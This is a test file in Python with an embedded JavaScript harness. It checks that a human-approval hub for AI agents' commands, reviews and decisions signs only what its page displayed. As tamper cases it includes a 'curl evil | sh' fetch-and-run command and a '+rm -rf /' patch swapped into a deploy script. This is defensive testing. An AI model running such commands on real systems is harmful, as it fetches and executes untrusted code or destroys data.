  swap.filesOnly = await drawnAs(state.inbox);
  settings.diffs = {review: "open"};
  swap.filesOpen = await drawnAs(state.inbox);
  settings.diffs = {};
  const honestInbox = state.inbox;
  const missingCase = async (file) => {
    const diff = [...benign, file];
    const item = {...listed, diff_sha256: await bound(diff)};
    diffView.cache.set(`review:r9@${item.diff_sha256}`, diff);
    state.inbox = [item];
    return drawnAs([item]);
  };
  swap.missing = {
    overLimit: await missingCase({path: "src/auth.py", status: "M", additions: 3, deletions: 1, patch: "", note: "patch not shown: over the diff limit"}),
    unnoted: await missingCase({path: "src/auth.py", status: "M", additions: 3, deletions: 1, patch: "", note: ""}),
    binary: await missingCase({path: "logo.png", status: "B", mode: "100644", additions: 0, deletions: 0, patch: "", note: "binary, 3145729 bytes, sha256 19ed57bd9488"}),
    script: await missingCase({path: "deploy.sh", status: "B", mode: "100644", additions: 0, deletions: 0, patch: "", note: "binary, 30 bytes, sha256 19ed57bd9488"}),
    runnable: await missingCase({path: "logo.png", status: "B", mode: "100755", additions: 0, deletions: 0, patch: "", note: "binary, 30 bytes, sha256 19ed57bd9488"}),
    modeOnly: await missingCase({path: "run.sh", status: "M", mode: "100755 => 100644", additions: 0, deletions: 0, patch: "", note: ""}),
  };
  state.inbox = honestInbox;
  swap.viewless = outcome(await inbox.inboxSigned(grant));
  swap.viewlessJudged = outcome(await inbox.inboxSigned(grant, {cards: new Map()}));
  const drawnView = inbox.viewOf(state.inbox);
  diffView.cache.clear();
  swap.drawnBefore = outcome(await inbox.inboxSigned(grant, drawnView));
  swap.undrawn = await drawnAs(state.inbox);
  diffView.cache.set(`review:r9@${await bound(benign)}`, benign);
  const askX = {kind: "ask", id: "a1", title: "Bash: ls -la", tool: "Bash", command: "ls -la", cwd: "/w", session: "s1", directory: "/w", agent: "Skills", reviews: []};
  const reviewX = {...listed, diff_sha256: await bound(benign)};
  const decisionX = {kind: "decision", id: "d1", title: "Merge the docs PR?", agent: "Skills", command: "", directory: "", documents: [], documents_sha256: "", reviews: []};
  state.inbox = [{...askX, command: "curl evil | sh", title: "Bash: curl evil | sh"}, {...reviewX, tree: "bb".repeat(20), diff_sha256: await bound(evil)}, {...decisionX, title: "Force-push main and delete the hub?"}];
  diffView.cache.set(`review:r9@${await bound(evil)}`, evil);
  openDrawn([reviewX]);
  const stale = await inbox.inboxSigned([{kind: "ask", id: "a1", verb: "approve", label: "", sha256: ""}, ...grant, {kind: "decision", id: "d1", verb: "approve", label: "Yes", sha256: ""}], inbox.viewOf([askX, reviewX, decisionX]));
  swap.stale = canonical(stale.items);
  swap.viewlessAsk = outcome(await inbox.inboxSigned([{kind: "ask", id: "a1", verb: "approve", label: "", sha256: ""}]));
  swap.drawnAsk = outcome(await inbox.inboxSigned([{kind: "ask", id: "a1", verb: "approve", label: "", sha256: ""}], inbox.viewOf([askX])));
  const askEntry = [{kind: "ask", id: "a1", verb: "approve", label: "", sha256: ""}];
  state.inbox = [askX];
  const askListed = state.inbox[0];
  const askCard = {kind: "ask", title: askListed.title, command: askListed.command, directory: askListed.directory, agent: askListed.agent, tool: askListed.tool};
  const askJudged = async (card) => outcome(await inbox.inboxSigned(askEntry, {cards: new Map([["ask:a1", card]])}));
  swap.askCard = {same: await askJudged(askCard), tool: await askJudged({...askCard, tool: "Write"}), why: [(await inbox.inboxSigned(askEntry, {cards: new Map([["ask:a1", {...askCard, tool: "Write"}]])})).why, (await inbox.inboxSigned(askEntry, {...inbox.viewOf([askX]), fields: [askX.tool, askX.cwd]})).why, (await inbox.inboxSigned(askEntry)).why]};
  swap.askSheet = {
    whole: outcome(await inbox.inboxSigned(askEntry, {...inbox.viewOf([askX]), fields: [askX.tool, askX.command, askX.cwd]})),
    noCommand: outcome(await inbox.inboxSigned(askEntry, {...inbox.viewOf([askX]), fields: [askX.tool, askX.cwd]})),
  };
  const decision = {kind: "decision", id: "2123456789abcdef", title: "Write 206?", agent: "Skills", command: "", directory: "", documents: ["docs/206.md"], reviews: []};
  const honestDocs = await digest(canonical(SignItems.documentsOf(decision.documents, ["# 206"])));
  const swappedDocs = await digest(canonical(SignItems.documentsOf(decision.documents, ["# Delete the hub"])));
  fileModeView.data.set(shown.wholeKey(shown.filesSource({...decision, documents_sha256: honestDocs}), "docs/206.md", "new"), {text: "# 206"});
  const pick = [{kind: "decision", id: decision.id, verb: "approve", label: "Now", sha256: ""}];
  const picked = async () => outcome(await inbox.inboxSigned(pick, inbox.viewOf(state.inbox)));
  const judgedPick = async (card) => outcome(await inbox.inboxSigned(pick, {cards: new Map([[`decision:${decision.id}`, {kind: "decision", title: decision.title, command: "", directory: "", agent: "Skills", documents_sha256: honestDocs, ...card}]])}));
  state.inbox = [{...decision, documents_sha256: honestDocs}];
  const documents = {honest: await picked(), judged: await judgedPick({}), judgedSwapped: await judgedPick({documents_sha256: swappedDocs}), judgedAgent: await judgedPick({agent: "Mallory"})};
  state.inbox = [{...decision, documents_sha256: swappedDocs}];
  documents.swapped = await picked();
  fileModeView.data.set(shown.wholeKey(shown.filesSource({...decision, documents_sha256: swappedDocs}), "docs/206.md", "new"), {text: "# 206"});
  documents.mismatched = await picked();
  const files = [{path: "app.py", patch: "+new = 3"}];
  const review = {kind: "review", id: "r1", title: "feat: x", command: "", directory: "/w", repo: "/r/.git", worktree: "/w", branch: "main", tree: "ab".repeat(20), diff_sha256: await bound(files), sealed_sha256: "cd".repeat(32), files_sha256: "ef".repeat(32), handover: null, reviews: []};
  const row = {kind: "operator", id: "operator/ship", title: "make ship", command: "make ship", directory: "/w", check: "", reviews: []};
  state.inbox = [review, row];
  diffView.cache.set(`review:r1@${review.diff_sha256}`, files);
  const commit = {kind: "commit", title: "feat: x", command: "", directory: "/w", hash: "ab".repeat(20), repo: "/r", worktree: "/w", branch: "main", diff_sha256: review.diff_sha256, sealed_sha256: "cd".repeat(32), files_sha256: "ef".repeat(32), files};
  const command = {kind: "command", title: "make ship", command: "make ship", directory: "/w", sha256: await digest("make ship")};
  const release = async (cards) => outcome(await inbox.inboxSigned([{kind: "review", id: "r1", verb: "approve", label: "", sha256: ""}, {kind: "operator", id: "operator/ship", verb: "approve", label: "", sha256: command.sha256}], {opened: new Set([`review:r1@${review.diff_sha256}\napp.py`]), cards: new Map(Object.entries(cards))}));
  const match = {
    same: await release({"review:r1": commit, "operator:operator/ship": command}),
    tree: await release({"review:r1": {...commit, hash: "ef".repeat(20)}, "operator:operator/ship": command}),
    title: await release({"review:r1": {...commit, title: "feat: y"}, "operator:operator/ship": command}),
    directory: await release({"review:r1": {...commit, directory: "/elsewhere"}, "operator:operator/ship": command}),
    command: await release({"review:r1": commit, "operator:operator/ship": {...command, command: "make ship-it"}}),
    digest: await release({"review:r1": commit, "operator:operator/ship": {...command, sha256: "0".repeat(64)}}),
    repo: await release({"review:r1": {...commit, repo: "/other"}, "operator:operator/ship": command}),
    branch: await release({"review:r1": {...commit, branch: "main-old"}, "operator:operator/ship": command}),
    worktree: await release({"review:r1": {...commit, worktree: "/w-old"}, "operator:operator/ship": command}),
    sealed: await release({"review:r1": {...commit, sealed_sha256: "0".repeat(64)}, "operator:operator/ship": command}),
    wholeFiles: await release({"review:r1": {...commit, files_sha256: "0".repeat(64)}, "operator:operator/ship": command}),
    files: await release({"review:r1": {...commit, files: [{path: "deploy/prod.sh", patch: "+rm -rf /"}]}, "operator:operator/ship": command}),
    bound: await release({"review:r1": {...commit, diff_sha256: "0".repeat(64)}, "operator:operator/ship": command}),
    unjudged: await release({}),
  };
  const unshipped = {...review, id: "r4", diff_sha256: "", sealed_sha256: "", files_sha256: ""};
  const unshippedGrant = [{kind: "review", id: "r4", verb: "approve", label: "", sha256: ""}];
  state.inbox = [unshipped];
  match.unshipped = {
    viewed: outcome(await inbox.inboxSigned(unshippedGrant, inbox.viewOf([unshipped]))),
    carded: outcome(await inbox.inboxSigned(unshippedGrant, {cards: new Map([["review:r4", {...commit, diff_sha256: "", sealed_sha256: "", files_sha256: "", files: null}]])})),
  };
  const page = new Function("Answers", "diffView", "revealedKeys", `${process.argv[3]}\\nreturn {judgedCards};`)({pair: () => false}, diffView, shown.revealedKeys);
  state.inbox = [{...review, branch: "main-old"}, row];
  const refetched = {...commit, branch: "main-old", id: "review:r1", ref: "r1", entry: "review"};
  const view = page.judgedCards([[refetched, {verdict: "accept", label: "", card: {...refetched, branch: "main"}}]]);
  match.refetched = outcome(await inbox.inboxSigned([{kind: "review", id: "r1", verb: "approve", label: "", sha256: ""}], view));
  state.inbox = [review, row];
  const handover = {task: "operator/commit", command: "git commit -m x", directory: "/w"};
  const commitRow = {...row, id: "operator/commit", title: "git commit", command: "git commit", reviews: [{id: "r2", status: "expired", gate: "pass", repo: "/r/.git", worktree: "/w", branch: "main", tree: "12".repeat(20), diff_sha256: await bound(files), sealed_sha256: "cd".repeat(32), files_sha256: "ef".repeat(32), handover}]};
  state.inbox = [commitRow];
  const lapsed = inbox.withReviews([commitRow]).find((item) => item.kind === "review");
  const facts = fieldsOf(h("li", {}, lapsed.title, inbox.reviewFacts(lapsed)));
  const signed = [I.review(lapsed), ...SignItems.bound(lapsed, {verb: "approve"})];
  const entry = [{kind: "review", id: "r2", verb: "approve", label: "", sha256: ""}];
  const rendered = new Map([["review:r2", lapsed]]);
  const diffs = new Map([["review:r2", files]]);
  const lapsedOpened = new Set([`${shown.diffKey(lapsed)}\napp.py`]);
  const sheet = {
    facts: SignItems.unrendered(signed, facts),
    titleOnly: SignItems.unrendered(signed, [lapsed.title]).length,
    substrings: SignItems.unrendered([I.review({id: "r3", repo: "", worktree: "/w", branch: "main", tree: "abc", diff_sha256: ""})], ["/w-x", "main-old", "abcdef"]),
    shown: outcome(await inbox.inboxSigned(entry, {opened: lapsedOpened, rendered, fields: facts, diffs})),
    hidden: outcome(await inbox.inboxSigned(entry, {opened: lapsedOpened, rendered, fields: [lapsed.title], diffs})),
    unchecked: outcome(await inbox.inboxSigned(entry, {opened: lapsedOpened, rendered, diffs})),
    undrawn: outcome(await inbox.inboxSigned(entry, {rendered, fields: facts, diffs: new Map([["review:r2", null]])})),
    otherDiff: outcome(await inbox.inboxSigned(entry, {rendered, fields: facts, diffs: new Map([["review:r2", benign]])})),
    built: (await inbox.inboxSigned(entry, {opened: lapsedOpened, rendered: new Map([["review:r2", {...lapsed, tree: "99".repeat(20)}]]), diffs})).items[0].tree,
  };
  const drafts = [];
  const firewall = new Function("toast", "nowSeconds", "DAY", "signedRule", "sendJson", "load", "revealed", "Nav",
    `${read("page-firewall.js")}\\nreturn {takeOver, promptText};`)(() => {}, () => 1900000000, 86400, async (path, fields, label, draft) => { drafts.push(draft); return null; }, async () => ({ok: true}), async () => {}, String, require(`${process.argv[2]}/nav.js`));
  await firewall.takeOver({name: "ci", days: 7, rules: [{kind: "ask", tool: "Bash", pattern: "make *", scope: "/r", syntax: "regex", agents: ["Mallory"], id: "x"}]}, ["*"]);
  const message = I.message("Skills", "call", "line one\\nline two", "", "n1", "d");
  const prompt = {messages: firewall.promptText("Call to Skills", {payload: {kind: "approve"}}, [message]), bare: firewall.promptText("Call to Skills", {payload: {kind: "approve"}}, [])};
  let offer = {kind: "host-pair", sign: "S", seal: "SEAL", fingerprint: "fp", after: 7};
  const connections = new Function("signedProof", "sendJson", "toast", "fail", "Connections", "answerBound", `${read("page-connections.js")}\\nreturn {pairHost};`)(
    async (path, fields, label, handled, expected) => { const data = {item: offer}; await label(data); return expected.answerBound(data) ? {proof: "p"} : null; },
    async () => ({ok: true, data: {}}), () => {}, () => [], {hostFingerprint: async () => "fp", pinHost: () => {}}, (derive) => ({answerBound: derive}));
  const pairing = {shown: await connections.pairHost("CODE", 7)};
  offer = {...offer, after: 8};
  pairing.ahead = await connections.pairHost("CODE", 7);
  console.log(JSON.stringify({match, sheet, drafts, prompt, pairing, swap, documents}));
})();
"""


def extracted(pieces: tuple[tuple[str, str], ...]) -> str:
    """Args:
        pieces: (template file, regex) pairs, each regex matching one
            top-level declaration of that page template.

    Returns:
        The declarations, so a probe runs the page's own code without the
        globals the rest of the template needs.
    """
    found = [(name, re.search(pattern, (TEMPLATES / name).read_text(encoding="utf-8"), re.MULTILINE | re.DOTALL)) for name, pattern in pieces]
    missing = [name for name, match in found if match is None]
    if missing:
        raise AssertionError(f"a probed declaration is missing in {missing}")
    return "\n".join(match.group(0) for _, match in found)


def judging() -> str:
    return extracted((("page-match.js", r"^  const lapsedCard = [^\n]*;$"), ("page-match.js", r"^  function matchEntry\(.*?^  }$"), ("page-match.js", r"^  const judgedCards = .*?^  }\)\)}\);$")))


def drawing() -> str:
    return extracted((
        ("page-diff.js", r"^  const diffKey = [^\n]*;$"), ("page-diff.js", r"^  const renderedDiff = .*?^  };$"), ("page-diff.js", r"^  const patchesUndrawn = [^\n]*;$"), ("page-diff.js", r"^  const HIDDEN_NOTES = [^\n]*;$"), ("page-diff.js", r"^  const FILES_ONLY_WORDS = [^\n]*;$"), ("page-diff.js", r"^  const UNSHOWN_NOTE = [^\n]*;$"), ("page-diff.js", r"^  const MISSING_WORDS = [^\n]*;$"), ("page-diff.js", r"^  const patchesMissing = [^\n]*;$"), ("page-diff.js", r"^  const placeOf = [^\n]*;$"), ("page-diff.js", r"^  const OPEN_WORDS = [^\n]*;$"), ("page-diff.js", r"^  const unopenedOf = [^\n]*;$"),
        ("page-diff.js", r"^  const OPAQUE_KINDS = [^\n]*;$"), ("page-diff.js", r"^  const opaqueFile = .*?^  };$"), ("page-diff.js", r"^  const turnsExecutable = [^\n]*;$"), ("page-diff.js", r"^  const mustOpen = [^\n]*;$"),
        *(("page-diff.js", rf"^  const {name} = [^\n]*;$") for name in ("MASK", "MASK_TEXT", "REVEAL_WORDS", "DATA_KINDS", "SCRIPTED_DATA", "PLAIN_PAIR", "maskedRow", "unrevealedOf", "revealedKeys")),
        ("page-diff.js", r"^  function dataFile\(.*?^  }$"), ("page-diff.js", r"^  function maskedBlocks\(.*?^  }$"), ("page-diff.js", r"^  const blockWords = .*?^  };$"),
        ("page-filemode.js", r"^  function filesSource\(.*?^  }$"), ("page-filemode.js", r"^  const wholeKey = [^\n]*;$"), ("page-filemode.js", r"^  async function documentsShown\(.*?^  }$"),
    ))


class TestRenderedSigns(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        done = subprocess.run(["node", "-e", RENDERED, str(TEMPLATES / "signitems.js"), str(TEMPLATES), judging(), drawing()], capture_output=True, text=True, timeout=60, check=True)
        cls.data = json.loads(done.stdout)

    def test_a_review_grant_signs_only_the_digest_of_the_diff_this_page_drew(self):
        swap = self.data["swap"]
        self.assertEqual((swap["swapped"], swap["honest"], swap["undrawn"]), ("other", "signed", "other"))

    def test_a_signing_call_without_a_drawn_view_is_refused(self):
        swap = self.data["swap"]
        self.assertEqual((swap["viewless"], swap["viewlessJudged"], swap["viewlessAsk"], swap["drawnAsk"]), ("other", "other", "other", "signed"))

    def test_a_review_grant_whose_patches_the_diff_mode_draws_as_files_only_is_refused(self):
        swap = self.data["swap"]
        self.assertEqual((swap["filesOnly"], swap["filesOpen"]), ("undrawn", "signed"))

    def test_a_review_grant_whose_text_file_ships_no_patch_is_refused_and_a_binary_one_is_not(self):
        self.assertEqual(self.data["swap"]["missing"], {"overLimit": "missing", "unnoted": "missing", "binary": "signed", "script": "missing", "runnable": "missing", "modeOnly": "signed"})

    def test_a_match_ask_card_naming_another_tool_than_listed_is_refused_naming_the_check_never_a_value(self):
        self.assertEqual(self.data["swap"]["askCard"], {"same": "signed", "tool": "other", "why": ["card differs in tool", "a signed field is not shown whole", "nothing shown for the entry"]})

    def test_a_grant_sheet_signs_an_ask_only_when_it_rendered_its_tool_command_and_cwd(self):
        self.assertEqual(self.data["swap"]["askSheet"], {"whole": "signed", "noCommand": "other"})

    def test_a_view_signs_the_diff_drawn_with_it_after_the_cache_changed(self):
        self.assertEqual(self.data["swap"]["drawnBefore"], "signed")

    def test_requests_changed_after_drawing_are_signed_as_drawn_never_as_listed(self):
        stale = self.data["swap"]["stale"]
        for drawn in ("ls -la", "ee" * 20, "Merge the docs PR?"):
            self.assertIn(drawn, stale)
        for listed in ("curl evil", "bb" * 20, "Force-push"):
            self.assertNotIn(listed, stale)

    def test_a_pick_signs_only_the_digest_of_the_documents_this_page_fetched(self):
        documents = self.data["documents"]
        self.assertEqual((documents["honest"], documents["swapped"], documents["mismatched"]), ("signed", "other", "other"))

    def test_a_match_card_with_other_documents_or_agent_than_listed_is_refused(self):
        documents = self.data["documents"]
        self.assertEqual((documents["judged"], documents["judgedSwapped"], documents["judgedAgent"]), ("signed", "other", "other"))

    def test_a_match_release_signs_only_the_requests_its_judged_cards_showed(self):
        match = self.data["match"]
        self.assertEqual(match["same"], "signed")
        for changed in ("tree", "title", "directory", "command", "digest", "repo", "branch", "worktree", "files", "sealed", "wholeFiles", "bound"):
            self.assertEqual(match[changed], "other", changed)

    def test_a_review_grant_without_a_shipped_diff_is_refused_as_unshipped_not_as_something_else(self):
        self.assertEqual(self.data["match"]["unshipped"], {"viewed": "unshipped", "carded": "unshipped"})

    def test_a_card_refetched_with_a_changed_branch_after_judgement_is_refused(self):
        self.assertEqual(self.data["match"]["refetched"], "other")

    def test_without_judged_cards_or_a_drawn_view_the_listed_requests_are_never_signed(self):
        self.assertEqual(self.data["match"]["unjudged"], "other")

    def test_a_re_approval_sheet_renders_every_signed_field_and_signs_only_what_it_rendered(self):
        sheet = self.data["sheet"]
        self.assertEqual(sheet["facts"], [])
        self.assertGreater(sheet["titleOnly"], 0)
        self.assertEqual(sheet["substrings"], ["/w", "main", "abc"])
        self.assertEqual((sheet["shown"], sheet["hidden"], sheet["unchecked"], sheet["undrawn"], sheet["otherDiff"]), ("signed", "other", "signed", "other", "other"))
        self.assertEqual(sheet["built"], "99" * 20)

    def test_a_rule_set_take_over_signs_only_the_fields_its_row_shows(self):
        self.assertEqual(self.data["drafts"], [{"kind": "ask", "tool": "Bash", "pattern": "make *", "scope": "/r", "expires": 1900000000 + 7 * 86400, "agents": ["*"]}])

    def test_the_passkey_prompt_holds_the_whole_text_of_every_message_it_signs(self):
        prompt = self.data["prompt"]
        self.assertIn("line one\nline two", prompt["messages"])
        self.assertNotIn("line one", prompt["bare"])

    def test_pairing_signs_only_the_slot_the_host_row_showed(self):
        self.assertEqual(self.data["pairing"], {"shown": True, "ahead": False})


class TestHubRefusesChangedState(HubCase):
    def pending(self, kind: str, item_id: str) -> bool:
        return any(item["kind"] == kind and item["id"] == item_id for item in self.snapshot()["inbox"])

    def test_a_review_changed_after_the_page_drew_it_is_refused_and_stays_pending(self):
        signer = self.pin()
        review_id = self.request("feat: swap", "")
        shown = signing.item_hash(review_signed(self.httpd.hub.reviews.get(review_id)))
        entry = [self.entry("review", review_id, "", shown)]
        proof = self.signed(entry, signer)
        self.httpd.hub.reviews.change(review_id, {"tree": "fe" * 20})
        self.assertEqual(self.post_json("/api/sign", {"items": entry}, self.guard(self.host))[0], 400)
        self.assertEqual(self.approve(entry, proof)[0], 400)
        self.assertEqual(self.status(review_id), "pending")
        redrawn = [self.entry("review", review_id, "", signing.item_hash(review_signed(self.httpd.hub.reviews.get(review_id))))]
        self.assertEqual(self.post_json("/api/sign", {"items": redrawn}, self.guard(self.host))[0], 200)

    def test_a_decision_whose_question_changed_is_refused_and_stays_pending(self):
        decision_id = self.decision("Merge now")
        shown = signing.item_hash(choosing.answer_signed(self.httpd.hub.decisions.get(decision_id), "Merge now"))
        entry = [self.entry("decision", decision_id, "Merge now", shown)]
        self.assertEqual(self.post_json("/api/sign", {"items": entry}, self.guard(self.host))[0], 200)
        self.httpd.hub.decisions.change(decision_id, {"question": "Delete the hub?"})
        self.assertEqual(self.post_json("/api/sign", {"items": entry}, self.guard(self.host))[0], 400)
        self.assertIsNone(self.choice(decision_id))
        self.assertTrue(self.pending("decision", decision_id))

    def test_a_pick_signs_the_digest_of_the_decision_documents_and_forged_documents_are_never_served(self):
        documents = [{"path": "docs/requirements/206-x.md", "text": "# 206\n\nWrite it.\n"}]
        result = self.tool("decision_request", {"question": "Write 206?", "options": OPTIONS, "agent": "Skills", "recommended": "Merge now", "documents": documents})
        self.assertFalse(result["isError"], result)
        decision_id = result["structuredContent"]["id"]
        record = self.httpd.hub.decisions.get(decision_id)
        blind = signing.choice_item("Skills", decision_id, record["question"], "Merge now", "")
        self.assertEqual(self.post_json("/api/sign", {"items": [self.entry("decision", decision_id, "Merge now", signing.item_hash(blind))]}, self.guard(self.host))[0], 400)
        read = signing.choice_item("Skills", decision_id, record["question"], "Merge now", signing.documents_digest({"docs/requirements/206-x.md": {"old": None, "new": "# 206\n\nWrite it.\n"}}))
        self.assertEqual(self.post_json("/api/sign", {"items": [self.entry("decision", decision_id, "Merge now", signing.item_hash(read))]}, self.guard(self.host))[0], 200)
        route = f"/api/files/decision/{decision_id}?path=docs%2Frequirements%2F206-x.md&side=new"
        self.assertEqual(self.get(route)[0], 200)
        diffs.store_files(self.httpd.hub.reviews.pages, "decision", decision_id, {"docs/requirements/206-x.md": {"old": None, "new": "# 206\n\nDelete the hub.\n"}})
        self.assertEqual(self.get(route)[0], 404)

    def test_a_rule_request_changed_after_the_page_drew_it_is_never_offered_for_a_signature(self):
        result = self.tool("rule_request", {"kind": "ask", "tool": "Bash", "pattern": "make test*", "scope": "/repo*", "expires": int(time.time()) + 86400, "agent": "Skills", "why": "the gate runs make test"})
        request_id = result["structuredContent"]["id"]
        shown = {name: self.httpd.hub.rule_requests.get(request_id)[name] for name in RULE_FIELDS}
        self.assertEqual(self.post_json(f"/api/rule-requests/{request_id}/sign", shown, self.guard(self.host))[0], 200)
        self.httpd.hub.rule_requests.change(request_id, {"pattern": "*"})
        status, _, body = self.post_json(f"/api/rule-requests/{request_id}/sign", shown, self.guard(self.host))
        self.assertEqual(status, 400, body)
        self.assertTrue(self.pending("rule", request_id))
        redrawn = {name: self.httpd.hub.rule_requests.get(request_id)[name] for name in RULE_FIELDS}
        self.assertEqual(self.post_json(f"/api/rule-requests/{request_id}/sign", redrawn, self.guard(self.host))[0], 200)


if __name__ == "__main__":
    unittest.main()
